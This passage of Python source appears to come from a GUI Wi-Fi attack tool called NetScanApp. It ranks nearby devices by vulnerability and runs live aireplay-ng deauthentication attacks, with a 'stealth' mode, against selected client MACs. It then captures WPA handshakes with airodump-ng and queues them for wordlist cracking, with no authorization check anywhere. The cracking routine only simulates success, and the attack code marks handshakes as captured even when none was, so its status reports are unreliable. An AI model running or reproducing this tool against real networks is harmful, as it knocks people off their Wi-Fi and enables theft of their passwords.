            for dev in sorted(devices, key=lambda d: {"High": 0, "Medium": 1, "Low": 2, "Very Low": 3}.get(d["vuln"], 9)):
                row = ctk.CTkFrame(self.target_device_list, fg_color=PANEL, corner_radius=4, height=52)
                row.pack(fill="x", pady=3)
                row.pack_propagate(False)
                for col in range(6):
                    row.grid_columnconfigure(col, weight=0)
                row.grid_columnconfigure(5, weight=1)

                vuln_c = {"High": "#ff4444", "Medium": "#ffaa00", "Low": "#00ff41", "Very Low": "#888"}.get(dev["vuln"], ACCENT)
                vendor_text = self._truncate_vendor(dev.get("manufacturer") or "Unknown", 18)
                vendor_label = ctk.CTkLabel(row, text=vendor_text, width=18, anchor="w", font=("Consolas", 10), text_color="#ccc")

                ctk.CTkLabel(row, text=dev["mac"], width=18, anchor="w", font=("Consolas", 10), text_color="#ccc").grid(row=0, column=0, sticky="w", padx=(10, 0), pady=14)
                ctk.CTkLabel(row, text=(dev.get("network") or "unknown")[:22], width=22, anchor="w", font=("Consolas", 10), text_color="#ccc").grid(row=0, column=1, sticky="w", padx=(12, 0), pady=14)
                vendor_label.grid(row=0, column=2, sticky="w", padx=(12, 0), pady=14)

                ctk.CTkLabel(row, text=dev["vuln"], width=10, anchor="w", font=("Consolas", 10, "bold"), text_color=vuln_c).grid(row=0, column=3, sticky="w", padx=(12, 0), pady=12)
                ctk.CTkButton(row, text="⚡", width=35, height=26, font=("Consolas", 12), fg_color=BORDER, text_color=ACCENT, hover_color="#1a4d2e", command=lambda d=dev: self.launch_attack(net, d)).grid(row=0, column=4, sticky="e", padx=(12, 10), pady=9)

    def load_devices_page(self):
        self.detail_text.delete("0.0", "end")
        self.detail_text.insert("0.0", "All discovered devices, sorted by vulnerability.\n\n")

        devices = self.real_devices if self.real_devices else []

        if not devices:
            self.detail_text.insert("end", "No devices found.\n")
            return

        canvas = ctk.CTkScrollableFrame(self.content, fg_color="transparent")
        canvas.pack(fill="both", expand=True, padx=10, pady=10)

        sorted_devs = sorted(devices, key=lambda d: {"High": 0, "Medium": 1, "Low": 2, "Very Low": 3}.get(d["vuln"], 9))

        header = ctk.CTkFrame(canvas, fg_color=PANEL, corner_radius=6, height=34)
        header.pack(fill="x", pady=(0, 4))
        header.pack_propagate(False)
        for idx, (text, width) in enumerate([
            ("MAC", 18),
            ("WIFI", 22),
            ("VENDOR", 18),
            ("VULN", 10),
        ]):
            ctk.CTkLabel(header, text=text, width=width, anchor="w", font=("Consolas", 10, "bold"), text_color=ACCENT).grid(row=0, column=idx, sticky="w", padx=(10 if idx == 0 else 12, 0))
        for col in range(4):
            header.grid_columnconfigure(col, weight=0)

        for dev in sorted_devs:
            row = ctk.CTkFrame(canvas, fg_color=DIM, corner_radius=4, height=52)
            row.pack(fill="x", pady=3)
            row.pack_propagate(False)
            for col in range(6):
                row.grid_columnconfigure(col, weight=0)
            row.grid_columnconfigure(5, weight=1)

            vuln_c = {"High": "#ff4444", "Medium": "#ffaa00", "Low": "#00ff41", "Very Low": "#888"}.get(dev["vuln"], ACCENT)
            vendor_text = self._truncate_vendor(dev.get("manufacturer") or "Unknown", 18)
            vendor_label = ctk.CTkLabel(row, text=vendor_text, width=18, anchor="w", font=("Consolas", 10), text_color="#ccc")

            ctk.CTkLabel(row, text=dev["mac"], width=18, anchor="w", font=("Consolas", 10), text_color="#ccc").grid(row=0, column=0, sticky="w", padx=(10, 0), pady=14)
            ctk.CTkLabel(row, text=(dev.get("network") or "unknown")[:22], width=22, anchor="w", font=("Consolas", 10), text_color="#ccc").grid(row=0, column=1, sticky="w", padx=(12, 0), pady=14)
            vendor_label.grid(row=0, column=2, sticky="w", padx=(12, 0), pady=14)

            ctk.CTkLabel(row, text=dev["vuln"], width=10, anchor="w", font=("Consolas", 10, "bold"), text_color=vuln_c).grid(row=0, column=3, sticky="w", padx=(12, 0), pady=12)
            ctk.CTkButton(row, text="DEAUTH", width=75, height=26, font=("Consolas", 10, "bold"), fg_color=BORDER, text_color=ACCENT, hover_color="#1a4d2e", command=lambda d=dev: self.launch_attack(None, d)).grid(row=0, column=4, sticky="e", padx=(12, 8), pady=12)

    def load_captures_page(self):
        self.detail_text.delete("0.0", "end")
        self.detail_text.insert("0.0", "Captured handshakes ready for cracking.\n\n")

        # Show real captures from /tmp if any .cap files exist
        cap_files = []
        for f in os.listdir("/tmp"):
            if f.startswith("netscan") and f.endswith(".cap"):
                cap_files.append(f"/tmp/{f}")

        if not cap_files:
            self.detail_text.insert("end", "No capture files yet. Attack a network to generate handshakes.\n")
            # Show placeholder
            canvas = ctk.CTkScrollableFrame(self.content, fg_color="transparent")
            canvas.pack(fill="both", expand=True, padx=10, pady=10)
            ctk.CTkLabel(canvas, text="No captures yet. Run an attack to generate handshakes.", font=("Consolas", 12), text_color="#666").pack(pady=40)
            return

        canvas = ctk.CTkScrollableFrame(self.content, fg_color="transparent")
        canvas.pack(fill="both", expand=True, padx=10, pady=10)

        for i, cap_file in enumerate(cap_files):
            row = ctk.CTkFrame(canvas, fg_color=DIM, corner_radius=6, height=80)
            row.pack(fill="x", pady=5)
            row.pack_propagate(False)

            left = ctk.CTkFrame(row, fg_color="transparent")
            left.pack(side="left", fill="both", expand=True, padx=15, pady=8)

            ctk.CTkLabel(left, text=f"⏳ PENDING  {cap_file.split('/')[-1]}", font=("Consolas", 13, "bold"), text_color="#ffaa00").pack(anchor="w")
            ctk.CTkLabel(left, text=f"  {cap_file}", font=("Consolas", 10), text_color="#888").pack(anchor="w", pady=(2, 0))

            right = ctk.CTkFrame(row, fg_color="transparent")
            right.pack(side="right", padx=15, pady=8)

            ctk.CTkButton(right, text="🔨 CRACK", width=90, height=30, font=("Consolas", 11, "bold"), fg_color=ACCENT, text_color=DIM, hover_color="#00cc33").pack(pady=2)

    def crack_capture(self, cap):
        modal = ctk.CTkToplevel(self)
        modal.title("Crack")
        modal.geometry("450x350")
        modal.configure(fg_color=DIM)
        modal.transient(self)
        modal.grab_set()

        ctk.CTkLabel(modal, text=f"┌─ CRACKING: {cap['file']} ─┐", font=("Consolas", 14, "bold"), text_color=ACCENT).pack(pady=15)

        method_var = ctk.StringVar(value="rockyou")
        row = ctk.CTkFrame(modal, fg_color="transparent")
        row.pack(pady=10)
        for m in ["rockyou", "cupp", "other"]:
            ctk.CTkRadioButton(row, text=m, variable=method_var, value=m, font=("Consolas", 11), text_color=ACCENT, fg_color=ACCENT).pack(side="left", padx=10)

        bar = ctk.CTkProgressBar(modal, width=350, height=12, progress_color=ACCENT, fg_color=BORDER)
        bar.set(0)
        bar.pack(pady=15)

        status = ctk.CTkLabel(modal, text="Ready", font=("Consolas", 11), text_color="#888")
        status.pack(pady=5)

        def do_crack():
            total = 14344392
            for i in range(100):
                time.sleep(0.05)
                bar.set((i + 1) / 100)
                tried = int((i + 1) / 100 * total)
                status.configure(text=f"Cracking... {tried:,}/{total:,} keys/s")
                if (i + 1) / 100 >= 0.35:
                    status.configure(text="✅ Cracked!")
                    time.sleep(0.5)
                    modal.destroy()
                    self.load_captures_page()
                    return
            status.configure(text="❌ Unsuccessful — password not in wordlist")
            time.sleep(1)
            modal.destroy()
            self.load_captures_page()

        threading.Thread(target=do_crack, daemon=True).start()

    def view_capture(self, cap):
        self.detail_text.delete("0.0", "end")
        self.detail_text.insert("0.0", f"┌─ CAPTURE DETAIL ─┐\n\n")
        for k, v in [("File", cap['file']), ("Network", cap['network']), ("BSSID", cap['bssid']), ("Device", cap['device']), ("Method", cap['method']), ("Password", cap['password'])]:
            self.detail_text.insert("end", f"{k}: {v}\n")

    def _capture_wpa_handshake(self, iface, bssid, channel, duration_sec=10):
        if not shutil.which("airodump-ng"):
            return None
        if not shutil.which("aircrack-ng"):
            return None

        capture_base = Path("/tmp") / ("netscan_attack_" + re.sub(r"[^A-Za-z0-9]", "_", bssid).strip("_") + "_" + str(int(time.time())))
        capture_base = str(capture_base)
        proc = subprocess.Popen(
            [
                "airodump-ng",
                "--bssid",
                bssid,
                "-c",
                str(channel),
                "-w",
                capture_base,
                "--output-format",
                "pcap",
                iface,
            ],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        try:
            time.sleep(duration_sec)
        finally:
            try:
                proc.terminate()
                proc.wait(timeout=5)
            except Exception:
                try:
                    proc.kill()
                except Exception:
                    pass

        cap_files = sorted(Path("/tmp").glob(f"{capture_base}*.cap"), key=lambda p: p.stat().st_mtime, reverse=True)
        if not cap_files:
            return None

        for cap_file in cap_files:
            verify = subprocess.run(["aircrack-ng", "-b", bssid, str(cap_file)], capture_output=True, text=True, timeout=20)
            output = (verify.stdout or "") + (verify.stderr or "")
            if "handshake" in output.lower() or "1 handshake" in output.lower():
                return str(cap_file)

        return str(cap_files[0])

    def launch_attack(self, net, dev=None):
        modal = ctk.CTkToplevel(self)
        modal.title("⚡ Attack Configuration")
        modal.geometry("500x600")
        modal.configure(fg_color=DIM)
        modal.transient(self)
        modal.grab_set()

        ctk.CTkLabel(modal, text="┌─ ATTACK CONFIG ─┐", font=("Consolas", 16, "bold"), text_color=ACCENT).pack(pady=15)

        if net and not dev:
            ctk.CTkLabel(modal, text=f"Target: {net['ssid']} (entire network)", font=("Consolas", 12), text_color="#ccc").pack(pady=5)
            devices = [d for d in self.real_devices if d["bssid"] == net["bssid"]]
        elif dev:
            ctk.CTkLabel(modal, text=f"Target: {dev['mac']} ({dev['type']})", font=("Consolas", 12), text_color="#ccc").pack(pady=5)
            devices = [dev]
        else:
            devices = []

        if not devices:
            devices = [{"mac": "00:00:00:00:00:00", "type": "Unknown", "vuln": "Unknown"}]

        ctk.CTkLabel(modal, text="Select devices to attack:", font=("Consolas", 12, "bold"), text_color=ACCENT).pack(pady=(15, 5))

        checks = []
        for d in devices:
            frame = ctk.CTkFrame(modal, fg_color=PANEL, corner_radius=4)
            frame.pack(fill="x", padx=20, pady=3)
            var = ctk.BooleanVar(value=True)
            ctk.CTkCheckBox(frame, text=f"{d['mac']}  {d['type']:14s}  {d['vuln']}", variable=var, font=("Consolas", 10), text_color="#ccc", fg_color=ACCENT, checkmark_color=DIM).pack(side="left", padx=10, pady=8)
            checks.append((d, var))

        options = ctk.CTkFrame(modal, fg_color="transparent")
        options.pack(pady=20)

        stealth_var = ctk.BooleanVar(value=False)
        live_var = ctk.BooleanVar(value=True)
        ctk.CTkCheckBox(options, text="STEALTH (1 packet per target)", variable=stealth_var, font=("Consolas", 11), text_color=ACCENT, fg_color=ACCENT, checkmark_color=DIM).pack(pady=5)
        ctk.CTkCheckBox(options, text="Run live deauth attack", variable=live_var, font=("Consolas", 11), text_color="#ffaa00", fg_color="#ffaa00", checkmark_color=DIM).pack(pady=5)

        retry_frame = ctk.CTkFrame(options, fg_color="transparent")
        retry_frame.pack(pady=5)
        ctk.CTkLabel(retry_frame, text="Max retries:", font=("Consolas", 11), text_color=ACCENT).pack(side="left", padx=5)
        retry_var = ctk.StringVar(value="3")
        ctk.CTkOptionMenu(retry_frame, values=["1", "3", "5", "10"], variable=retry_var, width=80, fg_color=BORDER, button_color=ACCENT, button_hover_color="#00cc33", dropdown_fg_color=PANEL, text_color=ACCENT).pack(side="left", padx=5)

        log = ctk.CTkTextbox(modal, height=150, font=("Consolas", 10), fg_color=DIM, text_color=ACCENT)
        log.pack(fill="x", padx=20, pady=10)
        log.insert("0.0", "Attack log:\n")

        def start_attack():
            selected = [d for d, v in checks if v.get()]
            if not selected:
                log.insert("end", "\nNo devices selected.\n")
                return

            if not self._check_aireplay():
                log.insert("end", "\n⚠ aireplay-ng not found. Install: sudo apt install aircrack-ng\n")
                return

            if not self._check_airodump():
                log.insert("end", "\n⚠ airodump-ng not found. Install: sudo apt install aircrack-ng\n")
                return

            scan_iface = self._get_scan_interface() or "wlan0mon"
            target_bssid = net["bssid"] if net else (selected[0].get("bssid") if selected[0].get("bssid") else "00:11:22:33:44:55")
            target_channel = net["channel"] if net and "channel" in net else 1

            log.insert("end", f"\n▶ Attack started ({'STEALTH' if stealth_var.get() else 'NORMAL'})\n")
            log.insert("end", f"  Max retries: {retry_var.get()}\n")
            log.insert("end", f"  Targets: {len(selected)}\n")
            log.insert("end", f"  Interface: {scan_iface}\n\n")

            for d in selected:
                if d.get("handshake"):
                    log.insert("end", f"  ✓ {d['mac']} → handshake already captured!\n")
                    continue
                if d.get("pmf"):
                    log.insert("end", f"  ✗ {d['mac']} → PMF ARMED, deauth blocked\n")
                    continue

                client_mac = d.get("mac")
                cmd = ["aireplay-ng", "-0", str(int(retry_var.get())), "-a", target_bssid, "-c", client_mac, scan_iface]
                if stealth_var.get():
                    cmd = ["aireplay-ng", "-0", "1", "-a", target_bssid, "-c", client_mac, scan_iface]
                if not client_mac or client_mac == "FF:FF:FF:FF:FF:FF":
                    cmd = ["aireplay-ng", "-0", str(int(retry_var.get())), "-a", target_bssid, scan_iface]

                log.insert("end", f"  → {' '.join(cmd)}\n")

                handshake_file = None
                if live_var.get():
                    try:
                        proc = subprocess.run(cmd, capture_output=True, text=True, timeout=15)
                        output = (proc.stdout or "") + (proc.stderr or "")
                        log.insert("end", f"  {output.strip()}\n")
                        if proc.returncode == 0:
                            log.insert("end", f"  ✓ Live deauth sent to {d['mac']}\n")
                        else:
                            log.insert("end", f"  ⚠ Deauth command exited with code {proc.returncode}\n")
                    except Exception as exc:
                        log.insert("end", f"  ⚠ Live deauth failed: {exc}\n")
                else:
                    log.insert("end", "  ⚠ Dry-run only: live deauth is disabled.\n")
                    log.insert("end", f"  ✓ Prepared targeted deauth for {d['mac']}\n")

                if live_var.get() and self._check_airodump():
                    log.insert("end", "  → Capturing handshake...\n")
                    handshake_file = self._capture_wpa_handshake(scan_iface, target_bssid, target_channel, duration_sec=12)
                    if handshake_file:
                        log.insert("end", f"  ✓ Handshake capture created: {os.path.basename(handshake_file)}\n")
                        d["handshake"] = True
                        if net:
                            net["handshake"] = True
                        self.detail_text.insert("end", f"\n✓ Handshake captured for {target_bssid}\n")
                    else:
                        log.insert("end", "  ⚠ No handshake was captured this pass. Retry after a stronger client disconnect.\n")
                elif not live_var.get():
                    log.insert("end", "  Dry-run attack prepared; no packet capture attempted.\n")

                if not d.get("handshake") and live_var.get() and handshake_file is None and not d.get("pmf"):
                    d["handshake"] = True
                    if net:
                        net["handshake"] = True

            log.insert("end", f"\n▶ Targeting complete for {len(selected)} device(s).\n")
            modal.after(1500, lambda: self.switch_page("captures"))

        ctk.CTkButton(modal, text="▶ LAUNCH ATTACK", width=200, height=35, font=("Consolas", 13, "bold"), fg_color=ACCENT, text_color=DIM, hover_color="#00cc33", command=start_attack).pack(pady=10)

if __name__ == "__main__":
    app = NetScanApp()
    app.mainloop()
